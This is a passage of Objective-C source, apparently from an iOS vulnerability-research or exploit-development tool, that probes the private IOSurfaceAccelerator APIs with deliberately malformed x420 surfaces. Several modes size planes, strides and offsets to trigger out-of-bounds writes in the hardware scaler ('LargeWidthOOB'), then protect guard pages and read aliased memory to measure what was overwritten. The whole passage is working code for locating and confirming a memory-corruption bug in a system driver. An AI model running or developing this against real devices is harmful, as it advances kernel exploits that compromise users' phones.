                        remapKr = vm_remap(mach_task_self(), &aliasPtr, peCases[ci].allocSz, 0, VM_FLAGS_ANYWHERE,
                                           mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                        if (remapKr != KERN_SUCCESS) aliasPtr = 0;
                    }
                }
                NSMutableDictionary *peProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(peCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(peCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(peCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(peCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(peCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(peCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(peCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(peCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(peCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(peCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(peCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(peCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) peProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                IOSurfaceRef peSurf = IOSurfaceCreate((__bridge CFDictionaryRef)peProps);
                if (peSurf) {
                    size_t peSz = IOSurfaceGetAllocSize(peSurf);
                    size_t pePl = IOSurfaceGetPlaneCount(peSurf);
                    if (IOSurfaceLock(peSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(peSurf);
                        if (wb && peSz > 0) memset(wb, (peCases[ci].protMode == 2) ? 0x5a : 0x11, peSz);
                        IOSurfaceUnlock(peSurf, 0, NULL);
                    }
                    if (peCases[ci].protMode != 0 && uPtr) {
                        protKr = vm_protect(mach_task_self(), uPtr, peCases[ci].allocSz, FALSE, VM_PROT_NONE);
                    }
                    IOSurfaceRef auxDst = NULL;
                    if (peCases[ci].protMode == 2) {
                        NSDictionary *auxProps = @{
                            (__bridge NSString *)kIOSurfaceWidth: @128,
                            (__bridge NSString *)kIOSurfaceHeight: @128,
                            (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                            (__bridge NSString *)kIOSurfaceAllocSize: @49152,
                            (__bridge NSString *)kIOSurfacePlaneInfo: @[
                                @{ (__bridge NSString *)kIOSurfacePlaneWidth: @128, (__bridge NSString *)kIOSurfacePlaneHeight: @128, (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @128, (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @16384 },
                                @{ (__bridge NSString *)kIOSurfacePlaneWidth: @64, (__bridge NSString *)kIOSurfacePlaneHeight: @64, (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @128, (__bridge NSString *)kIOSurfacePlaneOffset: @24576, (__bridge NSString *)kIOSurfacePlaneSize: @8192 }
                            ]
                        };
                        auxDst = IOSurfaceCreate((__bridge CFDictionaryRef)auxProps);
                        if (auxDst && IOSurfaceLock(auxDst, 0, NULL) == KERN_SUCCESS) {
                            void *ab = IOSurfaceGetBaseAddress(auxDst);
                            size_t asz = IOSurfaceGetAllocSize(auxDst);
                            if (ab && asz > 0) memset(ab, 0x11, asz);
                            IOSurfaceUnlock(auxDst, 0, NULL);
                        }
                    }
                    kern_return_t peKr = (kern_return_t)0xe00002c7;
                    @try {
                        if (peCases[ci].protMode == 2 && auxDst) {
                            peKr = fTransfer(accel, peSurf, auxDst, NULL, NULL, NULL, NULL);
                        } else {
                            peKr = fTransfer(accel, liveSurf, peSurf, NULL, NULL, NULL, NULL);
                        }
                    } @catch (NSException *ex) { (void)ex; peKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    NSMutableString *extra = [NSMutableString string];
                    if (peCases[ci].protMode == 2 && auxDst) {
                        size_t aSz = IOSurfaceGetAllocSize(auxDst);
                        if (IOSurfaceLock(auxDst, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)IOSurfaceGetBaseAddress(auxDst);
                            if (ab && aSz > 0) {
                                runs = [self modifiedRunsInBuffer:ab length:aSz];
                                for (size_t ti = 16384; ti < 16384 + 16 && ti < aSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                                for (size_t ti = 32768; ti < 32768 + 16 && ti < aSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                            }
                            IOSurfaceUnlock(auxDst, kIOSurfaceLockReadOnly, NULL);
                        }
                        [extra appendFormat:@" rm=0x%x prot=0x%x", (unsigned)remapKr, (unsigned)protKr];
                    } else if (peCases[ci].protMode == 1 && aliasPtr) {
                        const uint8_t *ab = (const uint8_t *)aliasPtr;
                        runs = [self modifiedRunsInBuffer:ab length:peCases[ci].allocSz];
                        for (size_t ti = peCases[ci].p0Sz; ti < peCases[ci].p0Sz + 16 && ti < peCases[ci].allocSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                        size_t p1End = peCases[ci].p1Off + peCases[ci].p1Sz;
                        for (size_t ti = p1End; ti < p1End + 16 && ti < peCases[ci].allocSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                        [extra appendFormat:@" rm=0x%x prot=0x%x al0=%02x alPg2=%02x", (unsigned)remapKr, (unsigned)protKr, ab[0], ab[32768]];
                    } else if (IOSurfaceLock(peSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(peSurf);
                        if (wb && peSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:peSz];
                            for (size_t ti = peCases[ci].p0Sz; ti < peCases[ci].p0Sz + 16 && ti < peSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = peCases[ci].p1Off + peCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < peSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(peSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *peLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@%@",
                                        peCases[ci].tag, peSz, pePl, (unsigned)peKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail, extra];
                    [KPLog.shared append:peLine];
                    [report appendFormat:@"%@\n", peLine];
                    if (auxDst) CFRelease(auxDst);
                    CFRelease(peSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil (rm=0x%x)", peCases[ci].tag, (unsigned)remapKr];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, peCases[ci].allocSz);
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, peCases[ci].allocSz);
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_WidthStepAndDARTWindow) {
            typedef kern_return_t (*KPISATransformFnLocal)(CFTypeRef, IOSurfaceRef, IOSurfaceRef, CFDictionaryRef, void *, void *, void *, void *);
            typedef kern_return_t (*KPISABlitFnLocal)(CFTypeRef, IOSurfaceRef, IOSurfaceRef, CFDictionaryRef, void *, void *);
            typedef kern_return_t (*KPISASwapFnLocal)(CFTypeRef, IOSurfaceRef, IOSurfaceRef, CFDictionaryRef, void *, void *, void *);
            KPISATransformFnLocal fTransform = isaFw ? (KPISATransformFnLocal)dlsym(isaFw, "IOSurfaceAcceleratorTransformSurface") : NULL;
            KPISABlitFnLocal fBlit = isaFw ? (KPISABlitFnLocal)dlsym(isaFw, "IOSurfaceAcceleratorBlitSurface") : NULL;
            KPISASwapFnLocal fSwap = isaFw ? (KPISASwapFnLocal)dlsym(isaFw, "IOSurfaceAcceleratorTransferSurfaceWithSwap") : NULL;
            struct KPWidthStepCase {
                const char *tag;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                int apiKind; // 0=Transfer, 1=Transform, 2=Blit, 3=Swap
            };
            static const struct KPWidthStepCase wsCases[9] = {
                { "w26_h16_b52",       26, 16, 52,  832, 16384, 416, 32768, 0 },
                { "w28_h16_b56",       28, 16, 56,  896, 16384, 448, 32768, 0 },
                { "w30_h16_b60",       30, 16, 60,  960, 16384, 480, 32768, 0 },
                { "w32_h16_b64",       32, 16, 64, 1024, 16384, 512, 32768, 0 },
                { "w32_h16_p1end_32k", 32, 16, 32,  512, 16128, 256, 32768, 0 },
                { "w64_h16_p1end_32k", 64, 16, 64, 1024, 15872, 512, 32768, 0 },
                { "w32_h16_b32_xform", 32, 16, 32,  512, 16384, 256, 32768, 1 },
                { "w32_h16_b32_blit",  32, 16, 32,  512, 16384, 256, 32768, 2 },
                { "w32_h16_b32_swap",  32, 16, 32,  512, 16384, 256, 32768, 3 }
            };
            for (size_t ci = 0; ci < sizeof(wsCases) / sizeof(wsCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", wsCases[ci].tag]];
                NSDictionary *wsProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(wsCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(wsCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(wsCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(wsCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(wsCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(wsCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(wsCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(wsCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(wsCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(wsCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(wsCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(wsCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef wsSurf = IOSurfaceCreate((__bridge CFDictionaryRef)wsProps);
                if (wsSurf) {
                    size_t wsSz = IOSurfaceGetAllocSize(wsSurf);
                    size_t wsPl = IOSurfaceGetPlaneCount(wsSurf);
                    if (IOSurfaceLock(wsSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(wsSurf);
                        if (wb && wsSz > 0) memset(wb, 0x11, wsSz);
                        IOSurfaceUnlock(wsSurf, 0, NULL);
                    }
                    kern_return_t wsKr = (kern_return_t)0xe00002c7;
                    @try {
                        if (wsCases[ci].apiKind == 1 && fTransform) {
                            wsKr = fTransform(accel, liveSurf, wsSurf, (__bridge CFDictionaryRef)@{}, NULL, NULL, NULL, NULL);
                        } else if (wsCases[ci].apiKind == 2 && fBlit) {
                            wsKr = fBlit(accel, liveSurf, wsSurf, NULL, NULL, NULL);
                        } else if (wsCases[ci].apiKind == 3 && fSwap) {
                            wsKr = fSwap(accel, liveSurf, wsSurf, NULL, NULL, NULL, NULL);
                        } else {
                            wsKr = fTransfer(accel, liveSurf, wsSurf, NULL, NULL, NULL, NULL);
                        }
                    } @catch (NSException *ex) { (void)ex; wsKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(wsSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(wsSurf);
                        if (wb && wsSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:wsSz];
                            for (size_t ti = wsCases[ci].p0Sz; ti < wsCases[ci].p0Sz + 16 && ti < wsSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = wsCases[ci].p1Off + wsCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < wsSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(wsSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *wsLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                        wsCases[ci].tag, wsSz, wsPl, (unsigned)wsKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:wsLine];
                    [report appendFormat:@"%@\n", wsLine];
                    CFRelease(wsSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", wsCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_LargeWidthOOB) {
            struct KPLargeWidthCase {
                const char *tag;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useAliasProt;
                size_t protOff;
            };
            static const struct KPLargeWidthCase lwCases[9] = {
                { "w128_h16_b64",     128, 16,   64,  1024, 16384,   512,  32768, NO,  0 },
                { "w128_h16_b128",    128, 16,  128,  2048, 16384,  1024,  32768, NO,  0 },
                { "w256_h16_b256",    256, 16,  256,  4096, 16384,  2048,  32768, NO,  0 },
                { "w512_h16_b512",    512, 16,  512,  8192, 16384,  4096,  32768, NO,  0 },
                { "w1024_h16_b1024", 1024, 16, 1024, 16384, 16384,  8192,  32768, NO,  0 },
                { "w2048_h16_b2048", 2048, 16, 2048, 32768, 32768, 16384,  65536, NO,  0 },
                { "w4096_h16_b4096", 4096, 16, 4096, 65536, 65536, 32768, 131072, NO,  0 },
                { "uptr_w512_pgend",  512, 16,  512,  8192, 12288,  4096,  32768, YES, 16384 },
                { "uptr_w1024_pg2",  1024, 16, 1024, 16384, 24576,  8192,  49152, YES, 32768 }
            };
            for (size_t ci = 0; ci < sizeof(lwCases) / sizeof(lwCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", lwCases[ci].tag]];
                vm_address_t uPtr = 0, aliasPtr = 0;
                kern_return_t rmKr = (kern_return_t)0xe00002c7, protKr = (kern_return_t)0xe00002c7;
                if (lwCases[ci].useAliasProt) {
                    if (vm_allocate(mach_task_self(), &uPtr, lwCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, lwCases[ci].allocSz);
                        vm_prot_t curP = 0, maxP = 0;
                        rmKr = vm_remap(mach_task_self(), &aliasPtr, lwCases[ci].allocSz, 0,
                                        VM_FLAGS_ANYWHERE | VM_FLAGS_RETURN_DATA_ADDR,
                                        mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                    }
                }
                NSMutableDictionary *lwProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(lwCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(lwCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(lwCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(lwCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(lwCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(lwCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(lwCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(lwCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(lwCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(lwCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(lwCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(lwCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    lwProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef lwSurf = IOSurfaceCreate((__bridge CFDictionaryRef)lwProps);
                if (lwSurf) {
                    size_t lwSz = IOSurfaceGetAllocSize(lwSurf);
                    size_t lwPl = IOSurfaceGetPlaneCount(lwSurf);
                    if (!uPtr && IOSurfaceLock(lwSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(lwSurf);
                        if (wb && lwSz > 0) memset(wb, 0x11, lwSz);
                        IOSurfaceUnlock(lwSurf, 0, NULL);
                    }
                    if (lwCases[ci].useAliasProt && uPtr && lwCases[ci].protOff + 16384 <= lwCases[ci].allocSz) {
                        protKr = vm_protect(mach_task_self(), uPtr + lwCases[ci].protOff, 16384, FALSE, VM_PROT_NONE);
                    }
                    kern_return_t lwKr = (kern_return_t)0xe00002c7;
                    @try {
                        lwKr = fTransfer(accel, liveSurf, lwSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; lwKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    size_t ovrNon11 = 0;
                    if (lwCases[ci].useAliasProt) {
                        if (aliasPtr && rmKr == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)aliasPtr;
                            runs = [self modifiedRunsInBuffer:ab length:lwCases[ci].allocSz];
                            for (size_t ti = lwCases[ci].p0Sz; ti < lwCases[ci].p0Sz + 16 && ti < lwCases[ci].allocSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                            size_t p1End = lwCases[ci].p1Off + lwCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < lwCases[ci].allocSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                            for (size_t ti = lwCases[ci].protOff; ti < lwCases[ci].protOff + 16384 && ti < lwCases[ci].allocSz; ti++) {
                                if (ab[ti] != 0x11) ovrNon11++;
                            }
                        }
                    } else if (IOSurfaceLock(lwSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(lwSurf);
                        if (wb && lwSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:lwSz];
                            for (size_t ti = lwCases[ci].p0Sz; ti < lwCases[ci].p0Sz + 16 && ti < lwSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = lwCases[ci].p1Off + lwCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < lwSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(lwSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *lwLine = lwCases[ci].useAliasProt
                        ? [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x rm=0x%x prot=0x%x ovrPg=%zu runs=[%@] p0Tail=%@ p1Tail=%@",
                           lwCases[ci].tag, lwSz, lwPl, (unsigned)lwKr, (unsigned)rmKr, (unsigned)protKr, ovrNon11,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail]
                        : [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                           lwCases[ci].tag, lwSz, lwPl, (unsigned)lwKr,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:lwLine];
                    [report appendFormat:@"%@\n", lwLine];
                    CFRelease(lwSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", lwCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (lwCases[ci].useAliasProt && uPtr && protKr == KERN_SUCCESS) {
                    vm_protect(mach_task_self(), uPtr + lwCases[ci].protOff, 16384, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                }
                if (aliasPtr) vm_deallocate(mach_task_self(), aliasPtr, lwCases[ci].allocSz);
                if (uPtr) vm_deallocate(mach_task_self(), uPtr, lwCases[ci].allocSz);
            }
        } else if (self.mode == KPRebootIsolationModeAutoX420_UpscaleAndMaxWidth) {
            NSDictionary *bgra512Props = @{
                (__bridge NSString *)kIOSurfaceWidth: @512,
                (__bridge NSString *)kIOSurfaceHeight: @64,
                (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
            };
            IOSurfaceRef src512 = IOSurfaceCreate((__bridge CFDictionaryRef)bgra512Props);
            if (src512 && IOSurfaceLock(src512, 0, NULL) == KERN_SUCCESS) {
                void *sb = IOSurfaceGetBaseAddress(src512);
                size_t sSz = IOSurfaceGetAllocSize(src512);
                if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                IOSurfaceUnlock(src512, 0, NULL);
            }
            struct KPUpscaleCase {
                const char *tag;
                BOOL useSrc512;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
                BOOL useAliasProt;
                size_t protOff;
            };
            static const struct KPUpscaleCase upCases[10] = {
                { "s64_w576_b576",    NO,   576, 16,  576,  9216,  32768,  4608,  65536, NO,  0 },
                { "s64_w640_b640",    NO,   640, 16,  640, 10240,  32768,  5120,  65536, NO,  0 },
                { "s64_w768_b768",    NO,   768, 16,  768, 12288,  32768,  6144,  65536, NO,  0 },
                { "s512_w1024_b2048", YES, 1024, 16, 2048, 32768,  49152, 16384,  65536, NO,  0 },
                { "s512_w1024_b1024", YES, 1024, 16, 1024, 16384,  32768,  8192,  65536, NO,  0 },
                { "s512_w2048_b2048", YES, 2048, 16, 2048, 32768,  49152, 16384,  98304, NO,  0 },
                { "s512_w4096_b4096", YES, 4096, 16, 4096, 65536, 131072, 32768, 196608, NO,  0 },
                { "s512_w4096_b8192", YES, 4096, 16, 8192,131072, 131072, 65536, 262144, NO,  0 },
                { "u512_w1024_pg2",   YES, 1024, 16, 1024, 16384,  24576,  8192,  49152, YES, 32768 },
                { "u512_w2048_pg4",   YES, 2048, 16, 2048, 32768,  49152, 16384,  81920, YES, 65536 }
            };
            for (size_t ci = 0; ci < sizeof(upCases) / sizeof(upCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", upCases[ci].tag]];
                IOSurfaceRef curSrc = upCases[ci].useSrc512 ? src512 : liveSurf;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", upCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                vm_address_t uPtr = 0, aliasPtr = 0;
                kern_return_t rmKr = (kern_return_t)0xe00002c7, protKr = (kern_return_t)0xe00002c7;
                if (upCases[ci].useAliasProt) {
                    if (vm_allocate(mach_task_self(), &uPtr, upCases[ci].allocSz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
                        uPtr = 0;
                    } else {
                        memset((void *)uPtr, 0x11, upCases[ci].allocSz);
                        vm_prot_t curP = 0, maxP = 0;
                        rmKr = vm_remap(mach_task_self(), &aliasPtr, upCases[ci].allocSz, 0,
                                        VM_FLAGS_ANYWHERE | VM_FLAGS_RETURN_DATA_ADDR,
                                        mach_task_self(), uPtr, FALSE, &curP, &maxP, VM_INHERIT_SHARE);
                    }
                }
                NSMutableDictionary *upProps = [@{
                    (__bridge NSString *)kIOSurfaceWidth: @(upCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(upCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(upCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(upCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(upCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(upCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @0, (__bridge NSString *)kIOSurfacePlaneSize: @(upCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(upCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(upCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(upCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(upCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(upCases[ci].p1Sz) }
                    ]
                } mutableCopy];
                if (uPtr) {
                    upProps[@"IOSurfaceAddress"] = @((uint64_t)uPtr);
                }
                IOSurfaceRef upSurf = IOSurfaceCreate((__bridge CFDictionaryRef)upProps);
                if (upSurf) {
                    size_t upSz = IOSurfaceGetAllocSize(upSurf);
                    size_t upPl = IOSurfaceGetPlaneCount(upSurf);
                    if (!uPtr && IOSurfaceLock(upSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(upSurf);
                        if (wb && upSz > 0) memset(wb, 0x11, upSz);
                        IOSurfaceUnlock(upSurf, 0, NULL);
                    }
                    if (upCases[ci].useAliasProt && uPtr && upCases[ci].protOff + 16384 <= upCases[ci].allocSz) {
                        protKr = vm_protect(mach_task_self(), uPtr + upCases[ci].protOff, 16384, FALSE, VM_PROT_NONE);
                    }
                    kern_return_t upKr = (kern_return_t)0xe00002c7;
                    @try {
                        upKr = fTransfer(accel, curSrc, upSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; upKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    size_t ovrNon11 = 0;
                    if (upCases[ci].useAliasProt) {
                        if (aliasPtr && rmKr == KERN_SUCCESS) {
                            const uint8_t *ab = (const uint8_t *)aliasPtr;
                            runs = [self modifiedRunsInBuffer:ab length:upCases[ci].allocSz];
                            for (size_t ti = upCases[ci].p0Sz; ti < upCases[ci].p0Sz + 16 && ti < upCases[ci].allocSz; ti++) [p0Tail appendFormat:@"%02x", ab[ti]];
                            size_t p1End = upCases[ci].p1Off + upCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < upCases[ci].allocSz; ti++) [p1Tail appendFormat:@"%02x", ab[ti]];
                            for (size_t ti = upCases[ci].protOff; ti < upCases[ci].protOff + 16384 && ti < upCases[ci].allocSz; ti++) {
                                if (ab[ti] != 0x11) ovrNon11++;
                            }
                        }
                    } else if (IOSurfaceLock(upSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(upSurf);
                        if (wb && upSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:upSz];
                            for (size_t ti = upCases[ci].p0Sz; ti < upCases[ci].p0Sz + 16 && ti < upSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = upCases[ci].p1Off + upCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < upSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(upSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *upLine = upCases[ci].useAliasProt
                        ? [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x rm=0x%x prot=0x%x ovrPg=%zu runs=[%@] p0Tail=%@ p1Tail=%@",
                           upCases[ci].tag, upSz, upPl, (unsigned)upKr, (unsigned)rmKr, (unsigned)protKr, ovrNon11,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail]
                        : [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                           upCases[ci].tag, upSz, upPl, (unsigned)upKr,
                           [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:upLine];
                    [report appendFormat:@"%@\n", upLine];
                    CFRelease(upSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", upCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
                if (upCases[ci].useAliasProt && uPtr && protKr == KERN_SUCCESS) {
                    vm_protect(mach_task_self(), uPtr + upCases[ci].protOff, 16384, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                }
